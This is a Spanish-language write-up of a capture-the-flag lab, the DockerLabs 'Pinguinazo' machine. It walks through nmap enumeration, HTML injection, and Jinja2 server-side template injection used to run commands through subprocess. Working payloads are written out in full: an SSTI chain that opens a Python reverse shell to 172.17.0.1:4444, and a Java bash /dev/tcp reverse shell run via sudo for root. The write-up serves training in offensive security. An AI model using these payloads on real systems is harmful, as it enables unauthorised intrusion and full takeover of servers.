# Pinguinazo (DockerLabs)

Pinguinazo es una máquina fácil de DockerLabs. En ella repasamos cómo explotar vulnerabilidades en motores de plantillas.

Resumen:

- **Enumeración:** Escaneo con `nmap`.
- **Inyección HTML.**
- **Explotación SSTI.**
- **Ejecución de comandos remotos con `subprocess`.**
- **Obtención de una reverse shell en Python.**
- **Escalada de privilegios con `sudo` y ejecución de Java como root.**

## Enumeración

Empezamos la enumeración con un escaneo exhaustivo con nmap.

```perl
Starting Nmap 7.95 ( https://nmap.org ) at 2025-03-21 07:31 EDT
Nmap scan report for 172.17.0.2
Host is up (0.0000020s latency).
Not shown: 65534 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
5000/tcp open  http    Werkzeug httpd 3.0.1 (Python 3.12.3)
|_http-server-header: Werkzeug/3.0.1 Python/3.12.3
|_http-title: Pingu Flask Web
MAC Address: 02:42:AC:11:00:02 (Unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.93 seconds
```

Nmap nos reporta un solo puerto abierto HTTP con **Werkzeug 3.0.1** (un servidor web utilizado en aplicaciones **Flask**) el título nos lo confirma Pingu Flask Web.

Le echamos un vistazo a la web, solo hay un panel de registro donde se piden varios datos.

![web1.png](images/web1.png)

Rellenamos la solicitud y la página nos devuelve un saludo.

![saludo.png](images/saludo.png)

### Inyección HTML

Después de varias pruebas intentamos una inyección HTML con `<h1>momo</h1>` en el parámetro del nombre.

La inyección funciona, la aplicación web no valida adecuadamente los datos que el usuario ingresa y permite que el código HTML se ejecute.

![inyhtml.png](images/inyhtml.png)

## Explotación SSTI

Nos informamos que **Flask** usa **Jinja2** como su motor de plantillas por defecto probamos si es vulnerable a SSTI (**Server-side Template Injection)** introduciendo la expresión **`{{ 7 * 7 }}`**. La respuesta esperada en el servidor si es vulnerable debería ser 49 que es la multiplicación de los sietes.

![prueba1.png](images/prueba1.png)

![respuesta1.png](images/respuesta1.png)

La  prueba nos demuestra que la web es vulnerable a SSTI lo que hace que podamos ejecutar código usando `subprocess` y recibir las respuestas.

Usamos el siguiente comando para listar el contenido de la carpeta actual.

```python
{{"".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get("__builtins__").get("__import__")("subprocess").check_output("ls")}}
```

![respuesta2.png](images/respuesta2.png)

También podríamos ejecutar un comando como `whoami` para saber quién somos. En este caso Pinguinazo.

```python
{{ "". __class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get("__builtins__").get("__import__")("subprocess").check_output("whoami") }}
```

![prueba3.png](images/prueba3.png)

Visto esto nos será fácil conseguir una reverse shell para ganar acceso al servidor.

Este sería el comando.

```python
{{ "".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get("__builtins__").get("__import__")("subprocess").check_output(['python3', '-c', 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("172.17.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);']) }}

```

Lo ejecutamos y nos llega la reverse con el acceso al servidor como pinguinazo.

![ncrecibeok.png](images/ncrecibeok.png)

## Escalada de privilegios

Hacemos el tratamiento de la `tty` y empezamos con la escalada de privilegios con `sudo -l`.

![sudol.png](images/sudol.png)

Podemos ejecutar Java como root, para ello nos crearemos una reverse shell en Java que sacaremos de la página [https://www.revshells.com/](https://www.revshells.com/) y al ejecutarlo nos abrirá un shell como `root`.

Nuestra reverse shell será así.

```java
public class shell {
    public static void main(String[] args) {
        Process p;
        try {
            p = Runtime.getRuntime().exec("bash -c $@|bash 0 echo bash -i >& /dev/tcp/172.17.0.1/5555 0>&1");
            p.waitFor();
            p.destroy();
        } catch (Exception e) {}
    }
}
```

Creamos el script con `nano` y le damos permisos de ejecución, lo ejecutamos con sudo.

![shelljava.png](images/shelljava.png)

Ahora nos llega la shell pero como superusuario.

![root.png](images/root.png)

¡Máquina powneada!